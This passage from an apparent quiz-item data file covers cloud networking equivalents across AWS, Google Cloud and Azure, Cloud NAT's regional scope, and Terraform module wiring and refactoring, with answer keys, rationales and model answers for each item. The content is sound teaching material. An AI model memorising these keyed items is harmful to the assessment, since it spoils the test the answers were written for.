      { title: 'GitHub Docs: Configuring OpenID Connect in Amazon Web Services', url: 'https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/configuring-openid-connect-in-amazon-web-services', kind: 'official' },
      { title: 'GitHub Docs: OpenID Connect reference', url: 'https://docs.github.com/en/actions/reference/security/oidc', kind: 'official' },
      { title: 'AWS IAM User Guide: Security best practices in IAM', url: 'https://docs.aws.amazon.com/IAM/latest/UserGuide/best-practices.html', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: '52f88b1826c8b2c3',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-022',
    tags: ['aws', 'google-cloud', 'azure', 'cloud-networking', 'cloud-iam'],
    difficulty: 'intermediate',
    format: 'match-concepts',
    interaction: 'matching',
    title: 'The same building blocks on three providers',
    prompt:
      'A team that knows AWS will run a service on Google Cloud and on Azure. Match each job on the left with the components that do it on AWS, Google Cloud and Azure, in that order. One entry on the right matches nothing.',
    left: [
      { id: 'space', text: 'The private address space in which you create subnets and that isolates your workloads from other customers' },
      { id: 'filter', text: 'Stateful rules that filter traffic to and from individual instances or network interfaces, with replies allowed automatically' },
      { id: 'egress', text: 'Outbound internet access for instances that have no public address, with no unsolicited inbound connections' },
      { id: 'identity', text: 'An identity the code on a VM uses to call the provider\'s APIs, with short-lived credentials delivered by the platform and no key stored on the machine' },
      { id: 'grant', text: 'Giving a principal a set of permissions on a resource or a scope' },
    ],
    right: [
      { id: 'r-net', text: 'VPC · VPC network · virtual network' },
      { id: 'r-fw', text: 'security group · VPC firewall rule · network security group' },
      { id: 'r-nat', text: 'NAT gateway · Cloud NAT · NAT Gateway' },
      { id: 'r-wid', text: 'IAM role through an instance profile · service account attached to the VM · managed identity' },
      { id: 'r-grant', text: 'permissions policy attached to a role · role binding in an allow policy · role assignment' },
      { id: 'r-keys', text: 'IAM user access key · service account key · storage account key' },
    ],
    pairs: { space: 'r-net', filter: 'r-fw', egress: 'r-nat', identity: 'r-wid', grant: 'r-grant' },
    explanation:
      'The building blocks correspond closely, but their scope and their defaults do not, which is where migrations go wrong.\n\n- **Address space.** An AWS VPC is regional and each subnet sits in one Availability Zone. A Google Cloud VPC network is global and its subnets are regional. An Azure virtual network and its subnets span all the zones of their region.\n- **Stateful filtering.** AWS security groups only allow; Google Cloud firewall rules and Azure network security groups can allow or deny, with priorities. All three are stateful. Google Cloud rules are defined on the network and enforced per VM, targeted by network tags or service accounts.\n- **Outbound NAT.** A standard AWS NAT gateway is zonal (AWS also offers a regional mode); Cloud NAT is regional and configured on a Cloud Router; Azure NAT Gateway is attached to subnets.\n- **Workload identity.** Each platform delivers short-lived credentials to the VM for an identity you attach: a role through an instance profile, a service account, or a managed identity.\n- **Granting.** AWS attaches policies to identities (and resource policies to resources); Google Cloud binds roles to principals in allow policies on resources, inherited down the organisation, folder and project hierarchy; Azure assigns a role definition to a security principal at a scope (management group, subscription, resource group or resource).\n\nThe unused entry lists long-lived keys. They can authenticate the same calls, but they are stored secrets, which is exactly what the identity row avoids.',
    productionImplications:
      'Translating a design between providers is mostly about these differences in scope. A layout that needs one subnet per zone on AWS needs one subnet per region on Google Cloud; an AWS NAT design with one gateway per zone becomes one Cloud NAT per region. Identity translates cleanly only if the original design already avoided long-lived keys. Write the target design down in the target provider\'s terms and have someone who runs that provider review it.',
    misconceptions: [
      {
        claim: 'A VPC is the same thing on every provider.',
        correction: 'The name and the purpose match, but an AWS VPC is regional, a Google Cloud VPC network is global, and their subnets have different scopes.',
      },
      {
        claim: 'A service account key is the Google Cloud equivalent of an instance role.',
        correction: 'A key is a stored long-lived secret. The equivalent of an instance role is a service account attached to the VM, whose short-lived tokens the platform delivers.',
      },
    ],
    modelAnswer:
      'The address space is a VPC, a VPC network or a virtual network; the stateful per-instance filter is a security group, a VPC firewall rule or a network security group; outbound-only internet access is a NAT gateway, Cloud NAT or Azure NAT Gateway; the keyless VM identity is an instance-profile role, an attached service account or a managed identity; and granting permissions is a policy on a role, a role binding in an allow policy or a role assignment. The keys row is the trap, since keys are exactly what workload identity replaces. The point I would add is scope: AWS subnets are zonal, Google Cloud subnets are regional in a global network, and Azure subnets span the zones of their region.',
    followUps: [
      {
        prompt: 'On Google Cloud, where does an AWS habit of "one NAT gateway per zone" lead you astray?',
        difficulty: 'intermediate',
        keyPoints: [
          'Cloud NAT is regional and configured on a Cloud Router in a region',
          'It serves subnets in its own region only, so a multi-region VPC network needs one per region',
          'There is no per-zone gateway to place; it is a software-defined service, not an appliance',
        ],
        modelAnswer:
          'On Google Cloud you do not place NAT gateways per zone at all. Cloud NAT is a regional, software-defined service configured on a Cloud Router, and it serves the subnets of its own region. The habit to keep is per-region, not per-zone: a VPC network with subnets in two regions needs a Cloud NAT in each.',
      },
    ],
    prerequisites: ['Virtual networks and subnets', 'IAM principals and roles'],
    versions: [{ tech: 'AWS, Google Cloud and Azure documentation', range: 'read on 2026-12-14' }],
    references: [
      { title: 'Amazon VPC User Guide: How Amazon VPC works', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/how-it-works.html', kind: 'official' },
      { title: 'Google Cloud documentation: VPC networks', url: 'https://docs.cloud.google.com/vpc/docs/vpc', kind: 'official' },
      { title: 'Microsoft Learn: What is Azure Virtual Network?', url: 'https://learn.microsoft.com/en-us/azure/virtual-network/virtual-networks-overview', kind: 'official' },
      { title: 'Google Cloud documentation: VPC firewall rules', url: 'https://docs.cloud.google.com/firewall/docs/firewalls', kind: 'official' },
      { title: 'Microsoft Learn: Azure network security groups overview', url: 'https://learn.microsoft.com/en-us/azure/virtual-network/network-security-groups-overview', kind: 'official' },
      { title: 'Google Cloud documentation: IAM overview', url: 'https://docs.cloud.google.com/iam/docs/overview', kind: 'official' },
      { title: 'Microsoft Learn: What is Azure role-based access control (Azure RBAC)?', url: 'https://learn.microsoft.com/en-us/azure/role-based-access-control/overview', kind: 'official' },
      { title: 'Microsoft Learn: Managed identities for Azure resources', url: 'https://learn.microsoft.com/en-us/entra/identity/managed-identities-azure-resources/overview', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: '14683df420e64467',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-023',
    tags: ['aws', 'google-cloud', 'azure', 'cloud-networking', 'availability-zones'],
    difficulty: 'intermediate',
    format: 'multiple-choice',
    interaction: 'multi',
    title: 'Where the network scopes differ between providers',
    prompt:
      'A team is porting a network design from AWS to Google Cloud and Azure. Which statements are correct, according to the providers\' documentation? Select all that apply.',
    options: [
      {
        id: 'aws-zonal-subnets',
        text: 'An AWS subnet sits in a single Availability Zone, so instances spread over three zones need at least three subnets; a Google Cloud or Azure subnet spans the zones of its region.',
        rationale:
          'Correct. AWS states that each subnet must reside entirely within one Availability Zone. Google Cloud subnets are regional resources, and Azure states that virtual networks and subnets span all availability zones in a region.',
      },
      {
        id: 'gcp-global',
        text: 'One Google Cloud VPC network can hold subnets in several regions, and its routes and firewall rules are global resources; on AWS, each Region needs its own VPC.',
        rationale:
          'Correct. Google Cloud documents VPC networks, with their routes and firewall rules, as global resources whose subnets are regional. An AWS VPC belongs to one Region, so a multi-region design has one VPC per Region, connected by peering or a transit gateway if needed.',
      },
      {
        id: 'aws-nat-zone',
        text: 'A zonal AWS NAT gateway lives in one Availability Zone; if instances in other zones route through it and that zone fails, they lose internet access.',
        rationale:
          'Correct. AWS documents exactly this and recommends a NAT gateway per zone with same-zone routing; it also offers a regional NAT gateway that expands across zones.',
      },
      {
        id: 'gcp-stateless',
        text: 'Google Cloud VPC firewall rules are stateless like AWS network ACLs, so a VM that calls out needs an ingress rule for the replies.',
        rationale:
          'Google Cloud firewall rules are stateful: if a connection is allowed, its return traffic is allowed, and the documentation notes that you cannot write a rule to deny the response traffic.',
      },
      {
        id: 'cloud-nat-global',
        text: 'Because a Google Cloud VPC network is global, one Cloud NAT gateway serves the VMs without external addresses in every region of that network.',
        rationale:
          'Cloud NAT is created in the region of the subnets that need it and serves only subnets in that region. A network with subnets in two regions needs a gateway in each.',
      },
      {
        id: 'nsg-allow-only',
        text: 'Azure network security groups, like AWS security groups, can only contain allow rules, and anything not allowed is denied.',
        rationale:
          'Azure network security group rules have an action of allow or deny, evaluated by priority, and each group has default rules, including DenyAllInbound, that custom rules can override.',
      },
    ],
    answer: ['aws-zonal-subnets', 'gcp-global', 'aws-nat-zone'],
    explanation:
      'The same words hide different scopes.\n\n- **Subnets.** AWS subnets are zonal; Google Cloud subnets are regional; Azure subnets span all zones of their region. A zone-redundant AWS layout needs a subnet per zone; on the other two, zone placement is a property of each VM, not of the subnet.\n- **Networks.** A Google Cloud VPC network is global, with global routes and firewall rules, so VMs in two regions of one network can talk over internal addresses subject to firewall rules. An AWS VPC is regional.\n- **NAT.** A zonal AWS NAT gateway is a zonal dependency; Cloud NAT is regional; neither is global.\n- **Filtering.** Security groups (AWS), firewall rules (Google Cloud) and network security groups (Azure) are all stateful. Only AWS network ACLs, at the subnet level, are stateless. AWS security groups only allow; the other two support deny rules with priorities.',
    productionImplications:
      'Porting by name produces subtle outages: a single Cloud NAT created in one region "because the network is global", ingress rules opened for replies that were never needed, or AWS subnets sized as if they spanned a region. Port by responsibilities instead: for each flow, which component lets it in or out on the target provider, at which scope, and what happens when one zone or region fails.',
    misconceptions: [
      {
        claim: 'Global networking on Google Cloud means every networking service in that network is global.',
        correction: 'The network, its routes and its firewall rules are global; subnets, Cloud Routers and Cloud NAT are regional.',
      },
      {
        claim: 'Cloud firewalls are stateless, so return traffic always needs its own rule.',
        correction: 'Security groups, Google Cloud firewall rules and Azure network security groups are stateful. AWS network ACLs are the stateless exception.',
      },
    ],
    modelAnswer:
      'Three are right. AWS subnets are zonal, while Google Cloud subnets are regional and Azure subnets span the zones of their region. A Google Cloud VPC network is global, with global routes and firewall rules, whereas an AWS VPC is regional. And a zonal AWS NAT gateway is a single-zone dependency. The others are wrong: Google Cloud firewall rules are stateful, Cloud NAT is regional rather than global, and Azure network security groups support deny rules.',
    followUps: [
      {
        prompt: 'The team wants two regions on Google Cloud. What does the global VPC network simplify, and what does it not?',
        difficulty: 'advanced',
        keyPoints: [
          'One network with a subnet per region; internal addresses reach across regions subject to firewall rules',
          'Firewall rules and routes are defined once for the network',
          'Regional services (Cloud NAT, Cloud Routers, regional load balancers, databases) still need one per region',
          'Cross-region traffic still has latency and is charged; data residency still has to be designed',
        ],
        modelAnswer:
          'It removes the peering: one network with a subnet in each region, and VMs reach each other on internal addresses if the firewall allows it, with routes and rules defined once. It does not make the regional pieces global. Each region still needs its own Cloud Router and Cloud NAT, its own regional load balancing and database replicas, and cross-region calls still cost latency and money.',
      },
    ],
    prerequisites: ['Regions and availability zones', 'Subnets and routing'],
    versions: [{ tech: 'AWS, Google Cloud and Azure documentation', range: 'read on 2026-12-14', note: 'AWS added regional NAT gateways; the zonal mode remains the classic design.' }],
    references: [
      { title: 'Amazon VPC User Guide: Subnets for your VPC', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/configure-subnets.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: NAT gateway basics', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/nat-gateway-basics.html', kind: 'official' },
      { title: 'Amazon VPC User Guide: Regional NAT gateways for automatic multi-AZ expansion', url: 'https://docs.aws.amazon.com/vpc/latest/userguide/nat-gateways-regional.html', kind: 'official' },
      { title: 'Google Cloud documentation: VPC networks', url: 'https://docs.cloud.google.com/vpc/docs/vpc', kind: 'official' },
      { title: 'Google Cloud documentation: Cloud NAT overview', url: 'https://docs.cloud.google.com/nat/docs/overview', kind: 'official' },
      { title: 'Google Cloud documentation: VPC firewall rules', url: 'https://docs.cloud.google.com/firewall/docs/firewalls', kind: 'official' },
      { title: 'Microsoft Learn: What is Azure Virtual Network?', url: 'https://learn.microsoft.com/en-us/azure/virtual-network/virtual-networks-overview', kind: 'official' },
      { title: 'Microsoft Learn: Azure network security groups overview', url: 'https://learn.microsoft.com/en-us/azure/virtual-network/network-security-groups-overview', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: '87f7f055b123e160',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-024',
    tags: ['google-cloud', 'cloud-nat', 'vpc', 'network-diagnosis', 'regions'],
    difficulty: 'advanced',
    format: 'logs-metrics',
    interaction: 'single',
    title: 'New VMs in a second region cannot reach a partner API',
    prompt:
      'A Google Cloud project has one custom-mode VPC network, `shop-net`, with the subnet `apps-ew1` in `europe-west1` and, since this week, the subnet `apps-ew4` in `europe-west4`. VMs in both subnets have no external IP addresses. VMs in `europe-west1` call `https://api.partner.example` without trouble; the new VMs in `europe-west4` time out on the same call. The configuration summary and output below are constructed for this question.\n\nWhat is the cause?',
    exhibits: [
      {
        id: 'config',
        kind: 'table',
        title: 'shop-net configuration (summary)',
        columns: ['Component', 'Region', 'Configuration'],
        rows: [
          ['Route default-internet', 'global', '0.0.0.0/0 → default internet gateway'],
          ['Firewall allow-lb-8080', 'global', 'ingress TCP 8080 from the load balancer ranges to tag web'],
          ['Firewall (implied)', 'global', 'allow all egress; deny all ingress'],
          ['Cloud Router cr-ew1', 'europe-west1', 'network shop-net'],
          ['Cloud NAT nat-ew1 on cr-ew1', 'europe-west1', 'all subnet ranges in the region'],
        ],
      },
      {
        id: 'shell',
        kind: 'code',
        language: 'plaintext',
        title: 'On a VM in apps-ew4 (constructed output)',
        code: code`
          $ getent hosts api.partner.example
          198.51.100.23   api.partner.example
          $ curl -sS --max-time 10 https://api.partner.example/ping
          curl: (28) Connection timed out after 10002 milliseconds
        `,
      },
    ],
    options: [
      {
        id: 'regional-nat',
        text: 'Cloud NAT is regional: nat-ew1 serves only subnets in europe-west1, so the VMs in europe-west4 have no NAT; add a Cloud Router and Cloud NAT in europe-west4.',
        rationale:
          'Correct. A Cloud NAT gateway is created in the region of the subnets that need it and serves only those. The network being global does not make the gateway global.',
      },
      {
        id: 'ingress-reply',
        text: 'The replies from the partner API are dropped by the implied deny-ingress rule; add an ingress rule allowing TCP from 198.51.100.23 to the new VMs.',
        rationale:
          'VPC firewall rules are stateful: the reply to an allowed egress connection is allowed. The europe-west1 VMs work under the same rules, which also rules this out.',
      },
      {
        id: 'peering',
        text: 'Subnets in a second region form a separate network, so apps-ew4 needs VPC Network Peering with apps-ew1 before it can use nat-ew1.',
        rationale:
          'Both subnets belong to the same global VPC network; there is nothing to peer. Peering would not extend a regional NAT gateway to another region either.',
      },
      {
        id: 'nat-route',
        text: 'The default route sends traffic to the internet gateway instead of the NAT gateway; add a route 0.0.0.0/0 with nat-ew1 as the next hop, as for a NAT gateway on AWS.',
        rationale:
          'Cloud NAT is a distributed, software-defined service, not a proxy VM or appliance that a route points at. The europe-west1 VMs reach the internet through Cloud NAT with exactly this default route.',
      },
      {
        id: 'egress-denied',
        text: 'Egress from a newly created subnet is denied until a firewall rule allows it; add an egress rule for TCP 443 that targets the new VMs.',
        rationale:
          'Every VPC network has an implied allow-egress rule, and firewall rules belong to the network, not to a subnet. Nothing in the configuration denies egress.',
      },
    ],
    answer: 'regional-nat',
    explanation:
      'The difference between the working and the failing VMs is the region, and the only regional component on the outbound path is Cloud NAT.\n\nA Google Cloud VPC network, its routes and its firewall rules are global, so the default route and the implied allow-egress rule apply to both subnets equally. Cloud NAT is different: the gateway is configured on a Cloud Router in one region and serves subnets in that region. `nat-ew1` was set up for "all subnet ranges in the region", which means europe-west1. VMs in apps-ew4 have no external address and no NAT, so their connections to the internet cannot be translated and time out.\n\nThe fix is a Cloud Router and a Cloud NAT gateway in europe-west4. The firewall, route and peering options all contradict the evidence that the same rules work in europe-west1.',
    productionImplications:
      'Global networks invite the assumption that every network service is global. Before adding a region, list the regional components on each path: Cloud Routers and Cloud NAT, regional load balancers, private service connections, regional databases, and NAT IP addresses allow-listed by partners (the new region\'s NAT will use different addresses). Put the per-region pieces in an infrastructure module instantiated once per region, so a new region cannot be added without them.',
    misconceptions: [
      {
        claim: 'In a global VPC network, one Cloud NAT gateway covers every region.',
        correction: 'Cloud NAT is regional and serves subnets of its own region only.',
      },
      {
        claim: 'Outbound internet access on Google Cloud is configured with a route to the NAT gateway, as on AWS.',
        correction: 'Cloud NAT is not a proxy VM or an appliance that a route points at; it is a distributed, software-defined service configured on a Cloud Router for the subnets you choose.',
      },
    ],
    modelAnswer:
      'It is Cloud NAT. The network, the default route and the firewall rules are global and identical for both regions, and the europe-west1 VMs prove they work. But Cloud NAT is regional: nat-ew1 is on a Cloud Router in europe-west1 and covers the subnets of that region only. The new VMs in europe-west4 have no external address and no NAT, so their outbound connections time out. I would add a Cloud Router and Cloud NAT in europe-west4, and tell the partner about the new NAT addresses if they allow-list us.',
    followUps: [
      {
        prompt: 'The partner allow-lists source addresses. What do you need to tell them, and how do you keep it stable?',
        difficulty: 'intermediate',
        keyPoints: [
          'The new region\'s NAT uses different external addresses from europe-west1',
          'Reserve static external addresses for each Cloud NAT gateway instead of automatic allocation',
          'Send the partner the full list before moving traffic, and include enough addresses for peak connections',
        ],
        modelAnswer:
          'The europe-west4 gateway will use its own external addresses, so the partner sees traffic from new IPs and may block it. I would configure the Cloud NAT gateways with reserved static addresses rather than automatically allocated ones, size the number of addresses for peak connections, and send the partner the complete list before any traffic moves to the new region.',
      },
    ],
    prerequisites: ['NAT', 'Regions and zones', 'Stateful firewalls'],
    versions: [{ tech: 'Google Cloud documentation', range: 'read on 2026-12-14' }],
    references: [
      { title: 'Google Cloud documentation: Cloud NAT overview', url: 'https://docs.cloud.google.com/nat/docs/overview', kind: 'official' },
      { title: 'Google Cloud documentation: VPC networks', url: 'https://docs.cloud.google.com/vpc/docs/vpc', kind: 'official' },
      { title: 'Google Cloud documentation: VPC firewall rules', url: 'https://docs.cloud.google.com/firewall/docs/firewalls', kind: 'official' },
    ],
    estimatedSeconds: 120,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'distractors', 'explanation', 'references', 'claims'],
      fingerprint: 'f2b6d1f952dbaad4',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-025',
    tags: ['terraform', 'modules', 'variables', 'outputs', 'dependencies'],
    difficulty: 'intermediate',
    format: 'complete-code',
    interaction: 'fill-blanks',
    title: 'Completing a small Terraform module and its caller',
    prompt:
      'Complete the module `work_queue` and the production root configuration that uses it. The environment name must be rejected unless it is exactly `dev`, `staging` or `prod`; the job queue must send failed messages to the dead-letter queue created by the same module in the same environment; and the production configuration must grant its consumer access to the job queue that the module created. The configuration is constructed for this question and has not been applied.',
    template: {
      language: 'plaintext',
      code: code`
        # modules/work_queue/variables.tf
        variable "environment" {
          type = string
          validation {
            condition     = {{cond}}
            error_message = "environment must be dev, staging or prod."
          }
        }

        # modules/work_queue/main.tf
        resource "aws_sqs_queue" "dead_letter" {
          name = "orders-\${var.environment}-dlq"
        }

        resource "aws_sqs_queue" "jobs" {
          name = "orders-\${var.environment}"
          redrive_policy = jsonencode({
            deadLetterTargetArn = {{dlq}}
            maxReceiveCount     = 5
          })
        }

        # modules/work_queue/outputs.tf
        output "jobs_queue_arn" {
          value = {{out}}
        }

        # envs/prod/main.tf (its own variables and its own state)
        module "work_queue" {
          source      = "../../modules/work_queue"
          environment = "prod"
        }

        data "aws_iam_policy_document" "consume" {
          statement {
            actions   = ["sqs:ReceiveMessage", "sqs:DeleteMessage"]
            resources = [{{modref}}]
          }
        }
      `,
    },
    blanks: [
      {
        id: 'cond',
        options: [
          { id: 'contains', text: '`contains(["dev", "staging", "prod"], var.environment)`', rationale: 'Correct. `contains` checks membership of a list exactly, which is what the rule asks for.' },
          { id: 'regex', text: '`can(regex("dev|staging|prod", var.environment))`', rationale: 'The pattern is not anchored, so values such as `prod-old` or `mydev` also match.' },
          { id: 'in', text: '`var.environment in ["dev", "staging", "prod"]`', rationale: 'Terraform\'s expression language has no `in` operator; this does not parse.' },
          { id: 'nonempty', text: '`var.environment != ""`', rationale: 'Rejects only the empty string, so a typo such as `prd` would create a fourth set of queues.' },
        ],
        answer: 'contains',
      },
      {
        id: 'dlq',
        options: [
          { id: 'ref-arn', text: '`aws_sqs_queue.dead_letter.arn`', rationale: 'Correct. The reference gives the ARN of the queue created in this environment, and it is also how Terraform learns that `jobs` depends on `dead_letter` and must be created after it.' },
          { id: 'literal', text: '`"arn:aws:sqs:eu-west-1:111122223333:orders-prod-dlq"`', rationale: 'A hard-coded ARN points every environment at the production dead-letter queue, and Terraform sees no dependency, so it may create `jobs` before the dead-letter queue exists.' },
          { id: 'name', text: '`aws_sqs_queue.dead_letter.name`', rationale: 'The redrive policy needs the ARN of the dead-letter queue, not its name.' },
          { id: 'quoted', text: '`"aws_sqs_queue.dead_letter.arn"`', rationale: 'In quotes this is a literal string, not a reference: no value, no dependency.' },
        ],
        answer: 'ref-arn',
      },
      {
        id: 'out',
        options: [
          { id: 'jobs-arn', text: '`aws_sqs_queue.jobs.arn`', rationale: 'Correct. A module exposes values to its caller only through outputs, and the caller needs the job queue\'s ARN.' },
          { id: 'dlq-arn', text: '`aws_sqs_queue.dead_letter.arn`', rationale: 'That is the dead-letter queue; the consumer would be granted access to the wrong queue.' },
          { id: 'var', text: '`var.jobs_queue_arn`', rationale: 'The module creates the queue, so its ARN is a resource attribute, not an input the caller could know in advance.' },
        ],
        answer: 'jobs-arn',
      },
      {
        id: 'modref',
        options: [
          { id: 'module-output', text: '`module.work_queue.jobs_queue_arn`', rationale: 'Correct. A parent reads a child module\'s output as `module.<NAME>.<OUTPUT>`.' },
          { id: 'reach-in', text: '`module.work_queue.aws_sqs_queue.jobs.arn`', rationale: 'A caller cannot reach into a module\'s resources; only declared outputs are visible.' },
          { id: 'bare', text: '`aws_sqs_queue.jobs.arn`', rationale: 'There is no `aws_sqs_queue.jobs` in the root module; it exists only inside the module.' },
          { id: 'no-prefix', text: '`work_queue.jobs_queue_arn`', rationale: 'Without the `module.` prefix Terraform reads this as a resource type `work_queue`, which does not exist.' },
        ],
        answer: 'module-output',
      },
    ],
    explanation:
      'Each blank is one rule of module design.\n\n- **Validate inputs at the boundary.** A `validation` block with `contains` rejects unknown environments during planning, before anything is created. An unanchored regex or a non-empty check lets typos through.\n- **Reference, do not copy.** `aws_sqs_queue.dead_letter.arn` gives the right value for whichever environment applies the module and creates an implicit dependency: Terraform orders the dead-letter queue before the job queue. `depends_on` exists for dependencies Terraform cannot see, and the documentation calls it a last resort.\n- **Outputs are the interface.** Resources inside a module are private to it. The module decides what to publish (`output "jobs_queue_arn"`), and callers read it as `module.work_queue.jobs_queue_arn`.\n\nThe production directory uses the module with its own variables and its own state; staging uses the same module with `environment = "staging"` and a separate state, so a change to the module is planned in each environment separately.',
    productionImplications:
      'A good module has a small set of validated inputs, outputs that callers actually need, and no hard-coded identifiers of any environment. Hard-coded ARNs are the usual cause of a staging apply touching production resources. Pin module sources (a Git tag or registry version) so environments can move to a new module version one at a time, starting with dev.',
    misconceptions: [
      {
        claim: 'Terraform creates resources in the order they appear in the file.',
        correction: 'Order comes from the dependency graph built from references. Without a reference or `depends_on`, two resources may be created in parallel.',
      },
      {
        claim: 'A root configuration can use any resource inside a module it calls.',
        correction: 'Only the module\'s outputs are visible to the caller.',
      },
    ],
    modelAnswer:
      'I would validate the environment with contains on the three allowed names, so a typo fails at plan time. The redrive policy takes aws_sqs_queue.dead_letter.arn, a reference, which gives the right queue per environment and tells Terraform to create the dead-letter queue first. The module publishes aws_sqs_queue.jobs.arn as an output, and the production root reads it as module.work_queue.jobs_queue_arn, because callers only see outputs.',
    followUps: [
      {
        prompt: 'Staging and production both use this module. How do you roll out a change to the module without changing production first?',
        difficulty: 'intermediate',
        keyPoints: [
          'Version the module (a Git tag or a registry version) and pin each environment to a version',
          'Bump dev, then staging, plan and apply each, then production',
          'Each environment has its own state, so each plan shows only that environment\'s changes',
        ],
        modelAnswer:
          'I version the module, for example with a Git tag, and each environment pins its source to a version. A change goes out by bumping dev first, then staging, reviewing each plan, and only then production. Because each environment has its own state, each plan shows exactly what that environment will change.',
      },
    ],
    prerequisites: ['Terraform resources and state', 'Amazon SQS dead-letter queues'],
    versions: [{ tech: 'Terraform', range: '1.x' }],
    references: [
      { title: 'Terraform documentation: Input variables (validation)', url: 'https://developer.hashicorp.com/terraform/language/values/variables', kind: 'official' },
      { title: 'Terraform documentation: Output values', url: 'https://developer.hashicorp.com/terraform/language/values/outputs', kind: 'official' },
      { title: 'Terraform documentation: The depends_on meta-argument', url: 'https://developer.hashicorp.com/terraform/language/meta-arguments/depends_on', kind: 'official' },
      { title: 'Amazon SQS API Reference: SetQueueAttributes (RedrivePolicy)', url: 'https://docs.aws.amazon.com/AWSSimpleQueueService/latest/APIReference/API_SetQueueAttributes.html', kind: 'official' },
    ],
    estimatedSeconds: 150,
    review: {
      status: 'reviewed',
      method: 'docs',
      on: '2026-12-14',
      by: 'second-model',
      checks: ['key', 'explanation', 'references', 'claims'],
      fingerprint: '4e516404e56a4fe6',
      limitations:
        "Part 7E. Second-model review in two rounds against fetched GitHub Actions, AWS, Google Cloud, Azure, Terraform, Argo CD and Flux docs (where Flux pages disagree, no default is asserted); arithmetic and line numbers recomputed; prices illustrative and labelled. Round 2 re-checked each round-1 correction at its source. No human review.",
    },
  },
  {
    id: 'infra-delivery-026',
    tags: ['terraform', 'refactoring', 'moved-block', 'import', 'state'],
    difficulty: 'advanced',
    format: 'identify-bug',
    interaction: 'single',
    title: 'A refactor that plans to destroy the production database',
    prompt:
      'A pull request moves the production orders database from a resource in the root module into a new module, `orders_db`, without changing any argument. The plan posted by CI is shown, constructed for this question in the format Terraform prints. Team rules: every change goes through a pull request and is applied by the pipeline from the reviewed plan; nobody runs state commands by hand.\n\nWhat should the pull request add?',
    exhibits: [
      {
        id: 'plan',
        kind: 'code',
        language: 'plaintext',
        title: 'terraform plan (constructed, abridged)',
        code: code`
          Terraform will perform the following actions:

            # aws_db_instance.orders will be destroyed
            # (because aws_db_instance.orders is not in configuration)
            - resource "aws_db_instance" "orders" {
                - identifier = "orders-prod" -> null
                  # (41 unchanged attributes hidden)
              }

            # module.orders_db.aws_db_instance.this will be created
            + resource "aws_db_instance" "this" {
                + identifier = "orders-prod"
                  # (40 attributes hidden)
              }

          Plan: 1 to add, 0 to change, 1 to destroy.
        `,
      },
    ],
    options: [
      {
        id: 'moved',
        text: 'A `moved` block from `aws_db_instance.orders` to `module.orders_db.aws_db_instance.this`, then a new plan that shows no add and no destroy.',
        rationale:
          'Correct. A `moved` block records the change of address, so Terraform updates the state binding before planning and treats the object as if it had always lived at the new address. It is reviewable code, applied by the pipeline, which the team rules require.',
      },
      {
        id: 'import',
        text: 'An `import` block that imports `orders-prod` into `module.orders_db.aws_db_instance.this`, so the plan adopts the database instead of creating it.',
        rationale:
          'The create would become an import, but the old address would still be in the state with no configuration, so the plan would still destroy it, and the object it tracks is the same database. Two addresses would claim one real database, and the destroy would delete it.',
      },
      {
        id: 'cbd',
        text: '`lifecycle { create_before_destroy = true }` on the new resource, so the new instance exists before the old one is removed.',
        rationale:
          'The new instance would need the same identifier as the existing one, which cannot exist twice, and even if it could, it would be a new empty database: the setting moves no data.',
      },
      {
        id: 'prevent',
        text: '`lifecycle { prevent_destroy = true }` on the resource inside the module, so that Terraform refuses to destroy the database.',
        rationale:
          'The protection would apply to the new address. The address being destroyed is the old one, which has no configuration and therefore no lifecycle settings. It also would not turn the plan into a move.',
      },
      {
        id: 'nothing',
        text: 'Nothing: when it applies, Terraform will notice that both addresses use the identifier `orders-prod` and adopt the existing instance.',
        rationale:
          'Terraform tracks objects by address in the state, not by matching names. Without a recorded move, a new address is a new object and a missing address is a destroy.',
      },
    ],
    answer: 'moved',
    explanation:
